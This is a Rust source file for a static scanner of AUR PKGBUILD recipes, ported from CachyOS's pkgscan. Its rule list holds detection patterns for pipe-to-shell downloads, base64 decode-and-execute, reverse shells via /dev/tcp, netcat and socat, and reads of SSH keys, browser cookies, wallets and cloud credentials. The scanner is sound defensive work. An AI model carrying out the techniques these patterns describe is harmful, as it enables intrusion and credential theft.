// SPDX-License-Identifier: GPL-3.0-or-later
//! The scanner of AUR recipes. Ported from `pkgscan` of the CachyOS package installer
//! (https://github.com/CachyOS/packageinstaller, GPL-3.0-or-later; its files carry only the SPDX
//! line and no copyright holder, so none is named here): the line rules, the reading of the
//! PKGBUILD's arrays and assignments without running it, the checks of the sources and the masking
//! of the paths a build is meant to write to. What this file adds: text tricks (direction, invisible
//! characters, `\r`, NUL, ESC) in every file, `SKIP` sums and VCS sources as findings of their own,
//! install scriptlets named, every file read (not eight), and the `.SRCINFO` compared with what the
//! PKGBUILD plainly assigns. Not ported: the names that look alike, the git tracking of sources and
//! the translation machinery.
//!
//! It works on text only: nothing is sourced or executed. A list of findings, however short or
//! empty, says nothing about whether a recipe is safe: indirect variables, `eval`, code written by
//! `prepare()` and what the sources hold at download time are out of its sight.

#![allow(clippy::too_many_arguments)]
use std::{cell::Cell, collections::{HashMap, HashSet}, net::IpAddr};

use gettextrs::gettext;
use glib::{GString, Regex, RegexCompileFlags, RegexMatchFlags};

use crate::{
    marks::{Trick, odd, takes_colour, trick, visible_recipe},
    recipe::{File, Recipe, Source},
    shell::{self, Class, Reading},
};

const MAX_PER_RULE: usize = 5;
const MAX_EXCERPT: usize = 160;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum Severity {
    Info,
    Warning,
    Danger,
}

/// What was found, where, how serious, in words a person who does not program can follow.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub id: &'static str,
    pub severity: Severity,
    /// Empty for what concerns the package as a whole.
    pub file: String,
    /// 1-based; 0 when not tied to a line.
    pub line: u32,
    pub title: String,
    pub detail: String,
    /// The line, through `marks::visible_recipe`.
    pub excerpt: String,
}

#[derive(Debug, Default)]
pub struct Scan {
    pub findings: Vec<Finding>,
    /// Hosts the sources are downloaded from.
    pub hosts: Vec<String>,
    /// Files that run on the machine: install scriptlets, scripts, hooks, units.
    pub runs: Vec<String>,
}

// ---------------------------------------------------------------------------------------- rules

/// Something at the position of a command, as opposed to an argument or a string.
const CMD: &str = r"(?:^|[;&|({`]|\b(?:then|do|else|elif|if|while|exec|sudo|xargs|env|time|nice)\s|\bExec\s*=)\s*";
const SCRIPT: u8 = 2;
const PKGBUILD: u8 = 1;
const BOTH: u8 = 3;

struct Rule {
    id: &'static str,
    severity: Severity,
    scope: u8,
    /// Only the first rule of a group that matches a line is reported (1 net, 2 decode).
    group: u8,
    pattern: String,
    title: &'static str,
    detail: &'static str,
}

/// Marks a text for translation without translating it yet (`xgettext --keyword=noop`).
fn noop(text: &'static str) -> &'static str {
    text
}

fn rule(id: &'static str, severity: Severity, scope: u8, group: u8, pattern: String, title: &'static str, detail: &'static str) -> Rule {
    Rule { id, severity, scope, group, pattern, title, detail }
}

fn rules() -> Vec<Rule> {
    vec![
        rule("pipe-to-shell", Severity::Danger, BOTH, 1,
// a download that goes to a shell through bars is found by `follow_downloads`
            r#"\b(?:ba|z|da)?sh\b(?:\s+-\S+){0,8}\s+(?:<\s*)?<\(\s*(?:curl|wget)\b|\b(?:ba|z|da)?sh\b(?:\s+-\S+){0,8}\s+-\w*c\s+["']?(?:\$\(|`)\s*(?:curl|wget)\b|\b(?:ba|z|da)?sh\b[^|;&]{0,200}<<<\s*["']?(?:\$\(|`)\s*(?:curl|wget)\b|(?:\bsource|(?:^|[\s;&|({])\.)\s+<\(\s*(?:curl|wget)\b|\beval\b.*(?:\$\(|`)\s*(?:curl|wget)\b"#.into(),
            noop("Baixa um programa e o executa na hora"),
            noop("O código baixado roda sem ser guardado nem conferido, e pode mudar a qualquer momento.")),
        rule("download", Severity::Warning, BOTH, 1,
            format!(r"{CMD}(?:curl|wget|aria2c)\s|{CMD}git\s+(?:-\S+\s+)*clone\b"),
            noop("Baixa algo que não está na lista de fontes"),
            noop("Só os arquivos de source=() têm a soma conferida. Este download não tem.")),
        rule("decode-exec", Severity::Danger, BOTH, 2,
            r"\bbase64\s+(?:-d|-D|--decode)\b[^\n]*\|\s*(?:sudo\s+)?(?:ba|z|da)?sh\b|\beval\b[^\n]*\bbase64\b|\bxxd\s+-r\b[^\n]*\|\s*(?:ba|z|da)?sh\b".into(),
            noop("Decodifica um texto escondido e o executa"),
            noop("Codificar um comando antes de rodá-lo só serve para escondê-lo.")),
        rule("decode", Severity::Warning, BOTH, 2,
            r"\bbase64\s+(?:-d|-D|--decode)\b|\bopenssl\s+enc\s+-d\b|\bxxd\s+-r\b".into(),
            noop("Decodifica dados codificados"),
            noop("Veja o que são os dados decodificados e o que se faz com eles.")),
        rule("reverse-shell", Severity::Danger, BOTH, 0,
            r"/dev/(?:tcp|udp)/|\b(?:nc|ncat|netcat)\b[^\n]*\s-[a-zA-Z]*e\b|\bsocat\b[^\n]*\bexec:|\bbash\s+-i\s*>&".into(),
            noop("Abre uma conexão de rede pelo terminal"),
            noop("É assim que se começa o controle remoto de uma máquina. Montar ou instalar um pacote não precisa disso.")),
        rule("credentials", Severity::Danger, BOTH, 0,
            r"\.ssh/|\bid_(?:rsa|ed25519|ecdsa)\b|\.gnupg\b|/etc/shadow\b|\.aws/credentials|\.mozilla/|cookies\.sqlite|logins\.json|Login Data|\.config/(?:google-chrome|chromium|BraveSoftware|discord)|wallet\.dat|\.kube/config|\.netrc\b|\.git-credentials|\.local/share/keyrings".into(),
            noop("Acessa chaves, senhas ou dados do navegador"),
            noop("Estes arquivos guardam os seus acessos. Montar ou instalar um pacote nunca os usa.")),
        rule("root-access", Severity::Danger, BOTH, 0,
            r"/etc/sudoers|\bvisudo\b|/etc/polkit-1/rules\.d|/etc/ld\.so\.preload|/etc/pam\.d".into(),
            noop("Muda quem pode virar administrador"),
            noop("Mexer em sudo, polkit, PAM ou na lista de bibliotecas pré-carregadas pode dar acesso de administrador duradouro e silencioso.")),
        rule("destructive", Severity::Danger, BOTH, 0,
            format!(r#"{CMD}rm\s+(?:-\S+\s+)*["']?(?:/|~|\$HOME|\$\{{HOME\}})["']?/?\*?(?:\s|$)"#),
            noop("Apaga uma pasta inteira"),
            noop("Isto apaga a raiz do sistema ou a pasta pessoal.")),
        rule("obfuscated-escapes", Severity::Warning, BOTH, 0,
            r"(?:\\x[0-9a-fA-F]{2}){8,}|(?:\\[0-7]{3}){8,}".into(),
            noop("Tem texto escondido em códigos de escape"),
            noop("Um script legível não precisa escrever o texto byte a byte.")),
        rule("eval", Severity::Warning, BOTH, 0,
            format!(r"{CMD}eval\s"),
            noop("Roda um texto montado na hora"),
            noop("Com eval o comando que de fato roda não aparece no script. Veja de onde vem o texto.")),
        rule("privilege", Severity::Warning, PKGBUILD, 0,
            format!(r"{CMD}(?:sudo|doas|pkexec)\s|{CMD}su\s+(?:-\S*\s+)*\S"),
            noop("Pede direitos de administrador durante a montagem"),
            noop("A montagem roda como o seu usuário e não deve precisar de administrador.")),
        rule("home", Severity::Warning, BOTH, 0,
            r"(?<![A-Za-z0-9_])(?:\$HOME\b|\$\{HOME\}|~/)|(?<![A-Za-z0-9_.-])/home/|/root/".into(),
            noop("Mexe na pasta pessoal"),
            noop("Pacotes se instalam em pastas do sistema. Veja o que se lê ou escreve na pasta pessoal.")),
        rule("autostart", Severity::Warning, BOTH, 0,
            r"\bcrontab\b|/etc/cron|\.config/autostart|/etc/xdg/autostart|\.(?:bashrc|zshrc|bash_profile|zprofile|profile)\b|/etc/profile\.d|\bLD_PRELOAD=".into(),
            noop("Configura algo para rodar sozinho"),
            noop("Tarefas agendadas, itens de inicialização e arquivos de início do terminal continuam rodando depois da instalação.")),
        rule("service", Severity::Warning, BOTH, 0,
            format!(r"{CMD}systemctl\s+(?:-\S+\s+)*(?:enable|start|restart|mask|unmask)\b"),
            noop("Liga ou inicia um serviço"),
            noop("Quem liga os serviços de um pacote deve ser você.")),
        rule("setuid", Severity::Warning, BOTH, 0,
            format!(r"{CMD}chmod\s+(?:-\S+\s+)*(?:[4267][0-7]{{3}}\b|[ugoa]*\+[rwxX]*s)|{CMD}setcap\s"),
            noop("Dá direitos elevados a um programa"),
            noop("Um bit setuid ou uma capacidade faz o programa agir com mais direitos do que quem o abre.")),
        rule("tls-off", Severity::Warning, BOTH, 0,
            r"--no-check-certificate|\bcurl\b[^|;]*\s(?:-[a-zA-Z]*k[a-zA-Z]*|--insecure)(?:\s|$)|GIT_SSL_NO_VERIFY|sslVerify\s*=?\s*false|NODE_TLS_REJECT_UNAUTHORIZED".into(),
            noop("Desliga a conferência da identidade do servidor"),
            noop("Sem a conferência, qualquer um na rede pode trocar o arquivo baixado.")),
        rule("system-state", Severity::Warning, PKGBUILD, 0,
            format!(r"{CMD}(?:modprobe|insmod|iptables|nft|chattr|mount|sysctl|useradd|usermod|passwd|groupadd|pacman|systemd-run)\s"),
            noop("Muda o sistema durante a montagem"),
            noop("Uma montagem só cria arquivos dentro da própria pasta.")),
        rule("inline-script", Severity::Info, BOTH, 0,
            format!(r"{CMD}(?:python[0-9.]*|perl|ruby|node)\s+(?:-\S+\s+)*-[ce]\s"),
            noop("Roda um script embutido em outra linguagem"),
            noop("Leia o código embutido com o mesmo cuidado que o resto.")),
    ]
}

// ------------------------------------------------------------------------------------- regexes

struct Re(Regex, Cell<bool>);

impl Re {
    fn new(pattern: &str, flags: RegexCompileFlags) -> Re {
        let re = Regex::new(pattern, flags | RegexCompileFlags::OPTIMIZE, RegexMatchFlags::DEFAULT)
            .ok()
            .flatten()
            .unwrap_or_else(|| panic!("a pattern that compiles: {pattern}"));
        Re(re, Cell::new(false))
    }

    /// Byte positions of the first match from `start`; a failed match (the backtrack limit) is
    /// remembered in `failed` and counts as no match.
    fn find(&self, s: &str, start: usize, anchored: bool) -> Option<(usize, usize)> {
        let g = GString::from(s.replace('\0', " "));
        let flags = if anchored { RegexMatchFlags::ANCHORED } else { RegexMatchFlags::DEFAULT };
        match self.0.match_full(g.as_gstr(), start as i32, flags) {
            Ok(info) if info.matches() => info.fetch_pos(0).map(|(a, b)| (a as usize, b as usize)),
            Ok(_) => None,
            Err(_) => {
                self.1.set(true);
                None
            }
        }
    }

    fn is(&self, s: &str) -> bool {
        self.find(s, 0, false).is_some()
    }

    /// Every match: the whole and the groups, as text.
    fn all(&self, s: &str) -> Vec<Vec<String>> {
        let g = GString::from(s.replace('\0', " "));
        let mut out = Vec::new();
        if let Ok(info) = self.0.match_(g.as_gstr(), RegexMatchFlags::DEFAULT) {
            while info.matches() {
                out.push((0..info.match_count()).map(|i| info.fetch(i).map(|x| x.to_string()).unwrap_or_default()).collect());
                if info.next().is_err() {
                    self.1.set(true);
                    break;
                }
            }
        }
        out
    }

    fn replace(&self, s: &str, with: &str) -> String {
        let g = s.replace('\0', " ");
        match self.0.replace_literal(g.as_str(), 0, with, RegexMatchFlags::DEFAULT) {
            Ok(r) => r.to_string(),
            Err(_) => {
                self.1.set(true);
                g
            }
        }
    }

    fn failed(&self) -> bool {
        self.1.get()
    }
}

// ---------------------------------------------------------------------------- reading the text

/// A line of a script, with those that a backslash joins to it.
struct Logical {
    line: u32,
    raw: String,
    /// Without the comments.
    code: String,
    /// `code` with a dot in the place of every letter that is in quotes: what is left are the marks of the shell.
    bare: String,
    /// It begins inside a string, a substitution, an array or a here-document.
    open: bool,
    /// The lines joined to it that may also stand on their own.
    alone: Vec<String>,
    /// `code` without the quotes and backslashes in the middle of a word: `c\url` is `curl`.
    name: String,
    /// What it downloads goes to a shell.
    runs_download: bool,
}

impl Logical {
    /// Has the rules look at all: a command cut in two by the join, one glued by it to the word before, and one with
    /// quotes in its name.
    fn add_alone(&mut self) {
        let name = std::mem::take(&mut self.name);
        if !name.is_empty() && name != self.code {
            // the braces were counted already
            self.alone.push(name.replace(['{', '}'], ""));
        }
        for line in std::mem::take(&mut self.alone) {
            self.code += ";";
            self.code += &line;
        }
    }
}

/// Of each byte, whether it is a quote or a backslash that changes nothing in what bash runs: with a letter on each side,
/// or in a word with nothing in quotes that would mean something without them.
fn marks_in_a_name(text: &str, read: &Reading) -> Vec<bool> {
    let bytes = text.as_bytes();
    let mut out = vec![false; bytes.len()];
    let mut from = 0;
    let no_letter = |class: &Class| matches!(class, Class::Mark | Class::Join | Class::MayJoin);
    for run in read.class.chunk_by(|a, b| no_letter(a) == no_letter(b)) {
        let to = from + run.len();
        let letter = |at: Option<usize>| at.and_then(|at| bytes.get(at)).is_some_and(u8::is_ascii_alphanumeric);
        if no_letter(&run[0]) && letter(from.checked_sub(1)) && letter(Some(to)) {
            out[from..to].fill(true);
        }
        from = to;
    }
    let parts = |at: usize| read.class[at] == Class::Plain && b" \t\n;|&".contains(&bytes[at]);
    let plain = |at: usize| read.class[at] != Class::Literal || bytes[at].is_ascii_alphanumeric() || b"/._-+:".contains(&bytes[at]);
    let mut from = 0;
    while from < bytes.len() {
        let to = (from..bytes.len()).find(|at| parts(*at)).unwrap_or(bytes.len());
        if (from..to).all(plain) {
            (from..to).for_each(|at| out[at] |= read.class[at] == Class::Mark);
        }
        from = to + 1;
    }
    out
}

const DOWNLOADERS: [&str; 4] = ["curl", "wget", "fetch", "aria2c"];

/// Marks the lines whose download goes to a shell, through whatever commands: also when the shell is on a line after the
/// bar. It walks each line once.
fn follow_downloads(lines: &mut [Logical]) {
    #[derive(PartialEq)]
    enum Now {
        Nothing,
        Downloading,
        /// It went through a bar.
        Passed,
    }
    // where the pipeline that goes on from the line before began
    let mut from: Option<usize> = None;
    for n in 0..lines.len() {
        let code = std::mem::take(&mut lines[n].code);
        let bytes = code.as_bytes();
        let mut now = if from.is_some() { Now::Passed } else { Now::Nothing };
        if from.is_some() && begins_with_a_shell(&code) {
            lines[from.unwrap_or(n)].runs_download = true;
        }
        let (mut at, mut quote) = (0, None);
        while at < bytes.len() {
            let next = bytes.get(at + 1);
            match bytes[at] {
                b'|' if next == Some(&b'|') && quote.is_none() => {
                    now = Now::Nothing;
                    at += 1;
                }
                b'|' if now != Now::Nothing => {
                    at += usize::from(next == Some(&b'&'));
                    now = Now::Passed;
                    lines[n].runs_download |= begins_with_a_shell(&code[at + 1..]);
                }
                // a letter after it is still the first of a name: `\curl`
                b'\\' if quote != Some(b'\'') && !next.is_some_and(u8::is_ascii_alphanumeric) => at += 1,
                c @ (b'\'' | b'"') if quote.is_none_or(|open| open == c) => quote = if quote.is_none() { Some(c) } else { None },
                // before the first bar it may be in the address
                b';' if now == Now::Passed && quote.is_none() => now = Now::Nothing,
                b'&' if now == Now::Passed && quote.is_none() && next == Some(&b'&') => now = Now::Nothing,
                c if c.is_ascii_alphanumeric() || c == b'_' => {
                    let end = bytes[at..].iter().position(|c| !c.is_ascii_alphanumeric() && *c != b'_').map_or(bytes.len(), |end| at + end);
                    if now == Now::Nothing && DOWNLOADERS.contains(&&code[at..end]) {
                        now = Now::Downloading;
                    }
                    at = end;
                    continue;
                }
                _ => {}
            }
            at += 1;
        }
        let goes_on = now == Now::Passed && code.trim_end().trim_end_matches('&').ends_with('|');
        from = goes_on.then(|| from.unwrap_or(n));
        lines[n].code = code;
    }
}

/// Whether the command is a shell, or another language that runs what it reads, behind `sudo`, `env`, variables and options.
fn begins_with_a_shell(command: &str) -> bool {
    const BEFORE: [&str; 11] = ["sudo", "doas", "env", "exec", "command", "nohup", "nice", "time", "busybox", "setsid", "timeout"];
    let mut rest = command;
    // whether the word before may take this one with it: `-u name`, `A='a b'`
    let mut takes = false;
    for _ in 0..16 {
        rest = rest.trim_start_matches(|c: char| c.is_whitespace() || "({'\"\\!".contains(c));
        let end = rest.find(|c: char| !c.is_ascii_alphanumeric() && !"_./+=:$@%~-".contains(c)).unwrap_or(rest.len());
        let word = &rest[..end];
        let name = word.rsplit('/').next().unwrap_or(word);
        rest = &rest[end..];
        // what is glued to it may be empty, as in `sh$x`
        let whole = name.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').map_or(name, |end| &name[..end]);
        if matches!(whole, "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "perl" | "ruby" | "node") || name == "$SHELL" || whole.strip_prefix("python").is_some_and(|version| version.chars().all(|c| c.is_ascii_digit())) {
            return true;
        }
        let option = word.starts_with('-') || word.contains('=');
        if word.is_empty() || !(option || takes || BEFORE.contains(&name) || word.chars().all(|c| c.is_ascii_digit())) {
            return false;
        }
        takes = option;
    }
    false
}

/// The lines of a script of the shell, with backslash continuations joined and comments cut.
fn logical_lines(text: &str, read: &Reading) -> Vec<Logical> {
    let mut out: Vec<Logical> = Vec::new();
    let (mut at, mut joined) = (0, None);
    let in_a_name = marks_in_a_name(text, read);
    for (n, line) in text.split('\n').enumerate() {
        if !matches!(joined, Some(Class::Join | Class::MayJoin)) {
            out.push(Logical { line: n as u32 + 1, raw: line.to_string(), code: String::new(), bare: String::new(), open: read.open[n], alone: Vec::new(), name: String::new(), runs_download: false });
        }
        let l = out.last_mut().unwrap();
        if joined == Some(Class::MayJoin) {
            l.alone.push(line.trim_end_matches('\\').to_string());
        }
        for (i, c) in line.char_indices() {
            match read.class[at + i] {
                Class::Comment | Class::Join | Class::MayJoin => {}
                class => {
                    l.code.push(c);
                    if !in_a_name[at + i] {
                        l.name.push(c);
                    }
                    l.bare.push(if class == Class::Plain { c } else { '.' });
                }
            }
        }
        // where the reading stops, so does what is known of the line
        l.open |= read.lost < at + line.len();
        at += line.len() + 1;
        joined = read.class.get(at - 1).copied();
    }
    out.iter_mut().for_each(Logical::add_alone);
    out.retain(|l| !l.code.trim().is_empty());
    follow_downloads(&mut out);
    out
}

/// Whether a line that looks like a comment could end a string or a parenthesis of the lines before it, or have a command
/// in it, for a shell.
fn closes_or_runs(line: &str) -> bool {
    let closes = |open: char, close: char| {
        let mut depth = 0;
        line.chars().any(|c| {
            depth += i32::from(c == open) - i32::from(c == close);
            depth < 0
        })
    };
    line.contains(['\'', '"', '`']) || line.contains("$(") || closes('(', ')') || closes('{', '}')
}

/// The lines of a file that is not known to be of the shell. With `comments`, a whole line can be one: only when nothing
/// on it could close or run something, were it the shell after all, and when it does not go on the line before.
fn other_lines(text: &str, comments: bool) -> Vec<Logical> {
    let mut out: Vec<Logical> = Vec::new();
    let mut joined = false;
    for (n, line) in text.split('\n').enumerate() {
        let code = line.strip_suffix('\\').unwrap_or(line);
        if joined {
            let l = out.last_mut().unwrap();
            l.code += code;
            l.alone.push(code.to_string());
        } else if !(comments && line.trim_start().starts_with('#') && !closes_or_runs(line)) {
            out.push(Logical { line: n as u32 + 1, raw: line.to_string(), code: code.to_string(), bare: String::new(), open: true, alone: Vec::new(), name: String::new(), runs_download: false });
        } else {
            continue;
        }
        joined = code.len() < line.len();
    }
    out.iter_mut().for_each(Logical::add_alone);
    out.retain(|l| !l.code.trim().is_empty());
    follow_downloads(&mut out);
    out
}

/// Whether the file says what reads it, by its name or its first line. One that runs and does not may be given to bash.
fn has_language(f: &File) -> bool {
    f.data.starts_with(b"#!") || SCRIPT_EXT.iter().any(|end| f.name.ends_with(end))
}

/// Whether bash or sh reads the file.
fn is_shell(f: &File, installs: &[&str]) -> bool {
    if f.name == "PKGBUILD" || installs.contains(&f.name.as_str()) {
        return true;
    }
    let first = f.data.split(|b| *b == b'\n').next().unwrap_or_default();
    match String::from_utf8_lossy(first).strip_prefix("#!") {
        Some(program) => program.split([' ', '\t', '/']).any(|word| word == "sh" || word == "bash"),
        None => [".install", ".sh", ".bash"].iter().any(|end| f.name.ends_with(end)),
    }
}

struct Entry {
    value: String,
    raw: String,
    line: u32,
    /// Assigned at the top of the file (not inside a function, where `depends+=` is ordinary).
    top: bool,
}

#[derive(Default)]
struct Parsed {
    arrays: HashMap<String, Vec<Entry>>,
    scalars: HashMap<String, String>,
    /// What the values expanded take together, and whether one was left as it is written.
    expanded: Cell<usize>,
    too_long: Cell<bool>,
    /// Lines that only hold array data (names of dependencies, checksums...).
    data_line: Vec<bool>,
}

/// How long a value may be to be expanded and may become, and how much all of them may take: a recipe of a hundred bytes
/// can ask for more memory than there is.
const MAX_VALUE: usize = 16 * 1024;
const MAX_EXPANDED: usize = 4 * 1024 * 1024;

/// `$name`, `${name}` and `${name:-fallback}` with the top-level values known; others stay. A value that would go over the
/// limits stays as it is written, and `p.too_long` says so.
fn expand(value: &str, p: &Parsed) -> String {
    if !value.contains('$') {
        return value.to_string();
    }
    let expanded = (value.len() <= MAX_VALUE && p.expanded.get() <= MAX_EXPANDED).then(|| expand_within(value, p)).flatten();
    p.expanded.set(p.expanded.get() + expanded.as_ref().map_or(MAX_VALUE, String::len));
    expanded.unwrap_or_else(|| {
        p.too_long.set(true);
        value.to_string()
    })
}

fn expand_within(value: &str, p: &Parsed) -> Option<String> {
    let mut s = value.to_string();
    // more turns than recipes need; a value that adds to itself, as `CFLAGS="$CFLAGS -g"`, would never settle
    for _ in 0..8 {
        let mut out = String::new();
        let (mut rest, mut changed) = (s.as_str(), false);
        while let Some(at) = rest.find('$') {
            out.push_str(&rest[..at]);
            let after = &rest[at + 1..];
            let (name, len, fallback) = if let Some(inner) = after.strip_prefix('{') {
                match inner.find('}') {
                    Some(end) => {
                        let body = &inner[..end];
                        let n: String = body.chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '_').collect();
                        let tail = &body[n.len()..];
                        let fb = tail.strip_prefix(":-").or(tail.strip_prefix(":=")).or(tail.strip_prefix('-')).or(tail.strip_prefix('='));
                        (n, end + 2, fb.map(String::from))
                    }
                    None => (String::new(), 0, None),
                }
            } else {
                let n: String = after.chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '_').collect();
                let l = n.len();
                (n, l, None)
            };
            let valid = !name.is_empty() && !name.starts_with(|c: char| c.is_ascii_digit());
            let known = valid.then(|| p.scalars.get(&name).or_else(|| p.arrays.get(&name).and_then(|a| a.first()).map(|e| &e.raw))).flatten();
            if let (true, Some(v)) = (valid, known.or(fallback.as_ref())) {
                if out.len() + v.len() > MAX_VALUE {
                    return None;
                }
                out.push_str(v);
                changed = true;
                rest = &after[len..];
            } else {
                out.push('$');
                rest = after;
            }
        }
        out.push_str(rest);
        s = out;
        if !changed {
            break;
        }
    }
    Some(s)
}

/// The arrays and plain assignments of a PKGBUILD, read as text (nothing is run).
fn parse(text: &str, read: &Reading, res: &Res) -> Parsed {
    let mut p = Parsed { data_line: vec![false; text.matches('\n').count() + 3], ..Default::default() };
    let (mut counted, mut start_line) = (0usize, 1u32);
    for (from, name_end, name, top) in array_starts(text, read) {
        start_line += text[counted..from].matches('\n').count() as u32;
        counted = from;
        let (mut line, mut token_line, mut in_token, mut has_code) = (start_line, start_line, false, false);
        let mut token = String::new();
        let mut entries: Vec<Entry> = Vec::new();
        // the parentheses and the `${` open, where a blank parts no value from the next
        let (mut close, mut depth, mut braces) = (None, 0, 0);
        for (i, c) in text[name_end..].char_indices() {
            let class = read.class[name_end + i];
            if c == '\n' {
                line += 1;
            }
            if matches!(class, Class::Comment | Class::Join | Class::MayJoin) {
                continue;
            }
            if class == Class::Plain {
                // a command in it: `$(`, `<(`, a backtick
                has_code |= "(`;&|<>".contains(c);
                match c {
                    ')' if depth == 0 => {
                        close = Some(name_end + i);
                        break;
                    }
                    '(' => depth += 1,
                    ')' => depth -= 1,
                    '{' if text[..name_end + i].ends_with('$') => braces += 1,
                    '}' if braces > 0 => braces -= 1,
                    ' ' | '\t' | '\n' if depth == 0 && braces == 0 => {
                        if in_token {
                            entries.push(Entry { value: String::new(), raw: std::mem::take(&mut token), line: token_line, top });
                            in_token = false;
                        }
                        continue;
                    }
                    _ => {}
                }
            }
            if !in_token {
                (in_token, token_line) = (true, line);
            }
            if class != Class::Mark {
                token.push(c);
            }
        }
        if in_token {
            entries.push(Entry { value: String::new(), raw: token, line: token_line, top });
        }
        // `name=(); command` goes on with code behind the parenthesis
        if let Some(c) = close {
            let end = text[c..].find('\n').map_or(text.len(), |e| c + e);
            has_code |= (c + 1..end).any(|i| read.class[i] != Class::Comment && !b" \t".contains(&text.as_bytes()[i]));
        }
        has_code |= close.is_none_or(|c| c >= read.lost);
        for n in start_line..=line {
            if !has_code && (n as usize) < p.data_line.len() {
                p.data_line[n as usize] = true;
            }
        }
        p.arrays.entry(name).or_default().extend(entries);
    }
    for g in res.scalar.all(text) {
        let mut v = shell::without_comment(&g[2]).trim().to_string();
        if v.len() >= 2 && (v.starts_with('"') || v.starts_with('\'')) && v.ends_with(v.chars().next().unwrap()) {
            v = v[1..v.len() - 1].to_string();
        }
        p.scalars.insert(g[1].clone(), v);
    }
    let names: Vec<String> = p.arrays.keys().cloned().collect();
    for n in names {
        let values: Vec<String> = p.arrays[&n].iter().map(|e| expand(&e.raw, &p)).collect();
        for (e, v) in p.arrays.get_mut(&n).unwrap().iter_mut().zip(values) {
            e.value = v;
        }
    }
    p
}

/// `(start of line, end of "name=(", name)` of every array assignment that is code.
fn array_starts(text: &str, read: &Reading) -> Vec<(usize, usize, String, bool)> {
    let mut out = Vec::new();
    let mut at = 0;
    for (n, line) in text.split_inclusive('\n').enumerate() {
        let t = line.trim_start_matches([' ', '\t']);
        let name: String = t.chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '_').collect();
        let after = &t[name.len()..];
        if !name.is_empty() && !name.starts_with(|c: char| c.is_ascii_digit()) {
            let after = after.strip_prefix('+').unwrap_or(after);
            if after.starts_with("=(") && !read.open[n] {
                let end = at + (line.len() - after.len()) + 2;
                out.push((at, end, name, !line.starts_with([' ', '\t'])));
            }
        }
        at += line.len();
    }
    out
}

struct Res {
    scalar: Re,
    function_start: Re,
    plain_array: Re,
    home_assigned: Re,
    home_variable: Re,
    build_path: Re,
    redirect: Re,
    write: Re,
    blob: Re,
    runs: HashMap<String, Re>,
}

impl Res {
    fn new() -> Res {
        let m = RegexCompileFlags::MULTILINE;
        let n = RegexCompileFlags::DEFAULT;
        Res {
            scalar: Re::new(r"^[ \t]*([A-Za-z_][A-Za-z0-9_]*)=(?!\()(.*)$", m),
            function_start: Re::new(r"^\s*(?:function\s+)?([A-Za-z_][A-Za-z0-9_.+-]*)\s*\(\s*\)", n),
            plain_array: Re::new(r"^\s*(?:local\s+)?[A-Za-z_][A-Za-z0-9_]*\+?=\([^$`()]*\)?\s*$", n),
            home_assigned: Re::new(r"\b(?:HOME|[A-Z_]+_HOME|GOPATH)=", n),
            home_variable: Re::new(r"\$HOME\b|\$\{HOME\}", n),
            build_path: Re::new(r#"["']?\$\{?(pkgdir|srcdir|startdir|_?builddir)\}?(?:[^\s;|&)$`]|\$(?!\())*"#, n),
            redirect: Re::new(r#">{1,2}\s*["']?/(usr|etc|opt|var|boot|root|srv|bin|sbin|lib|lib64)/"#, n),
            write: Re::new(&format!(r#"{CMD}(install|cp|mv|mkdir|ln|rm|tee|touch|chown|chmod|rmdir)\s[^;|&]*?\s["']?/(usr|etc|opt|var|boot|root|srv|bin|sbin|lib|lib64)\b"#), n),
            blob: Re::new(r"[A-Za-z0-9+/]{160,}={0,2}", n),
            runs: HashMap::new(),
        }
    }
}

/// Up to after the `=` of the assignment the text begins with, if it does.
fn assignment(text: &str) -> Option<usize> {
    let blank = |c: char| c.is_ascii_whitespace();
    let mut rest = text.trim_start_matches(blank);
    for word in ["export", "local", "declare", "readonly"] {
        if let Some(after) = rest.strip_prefix(word).filter(|after| after.starts_with(blank)) {
            rest = after.trim_start_matches(blank);
            while word == "declare" && rest.starts_with('-') {
                rest = rest.trim_start_matches(|c| !blank(c)).trim_start_matches(blank);
            }
            break;
        }
    }
    let name = rest.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').filter(|end| *end > 0 && !rest.starts_with(|c: char| c.is_ascii_digit()))?;
    rest = &rest[name..];
    if rest.starts_with('[') {
        rest = &rest[rest.find(']')? + 1..];
    }
    rest = rest.strip_prefix('+').unwrap_or(rest).strip_prefix('=')?;
    Some(text.len() - rest.len())
}

/// Whether each time the text has `name` is one that begins a line and gives it a value.
fn only_given(text: &str, name: &str) -> bool {
    let gives = |line: &&str| line.trim_start().strip_prefix(name).is_some_and(|rest| {
        let rest = rest.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_');
        rest.strip_prefix('+').unwrap_or(rest).starts_with('=')
    });
    text.matches(name).count() == text.lines().filter(gives).count()
}

/// Whether the line (its `bare`) consists of variable assignments only, with no command behind them.
fn only_assigns(code: &str) -> bool {
    let (mut i, mut any) = (0, false);
    loop {
        let Some(end) = assignment(&code[i..]).map(|end| i + end) else {
            return any && code[i..].trim().is_empty();
        };
        any = true;
        i = end;
        let mut depth = 0i32;
        let mut stop = code.len();
        for (k, c) in code[i..].char_indices() {
            if c == '(' {
                depth += 1;
            } else if c == ')' && depth > 0 {
                depth -= 1;
            } else if depth == 0 && " \t;|&<>)".contains(c) {
                stop = i + k;
                break;
            }
        }
        i = stop;
        // a value still open goes on in the next line
        if depth > 0 {
            return true;
        }
    }
}

fn writes_outside_package(masked: &str, res: &Res) -> bool {
    if res.redirect.is(masked) {
        return true;
    }
    let Some((start, _)) = res.write.find(masked, 0, false) else { return false };
    // copying or linking from the system into the package is ordinary packaging
    let word = masked[start..].trim_start_matches(|c: char| !c.is_ascii_alphabetic());
    let cmd: String = word.chars().take_while(|c| c.is_ascii_alphabetic()).collect();
    if ["install", "cp", "ln", "mv"].contains(&cmd.as_str()) {
        let end = masked[start..].find([';', '|', '&']).map_or(masked.len(), |e| start + e);
        return !masked[start..end].trim_end().ends_with("PKGPATH");
    }
    true
}

fn has_encoded_blob(code: &str, res: &Res) -> bool {
    res.blob.all(code).iter().any(|g| {
        let t = &g[0];
        !t.chars().all(|c| c.is_ascii_hexdigit()) && t.matches('/').count() < t.len() / 12
    })
}

// ------------------------------------------------------------------------------ the findings

struct Report {
    out: Vec<Finding>,
    counts: HashMap<(String, &'static str, Severity), usize>,
}

impl Report {
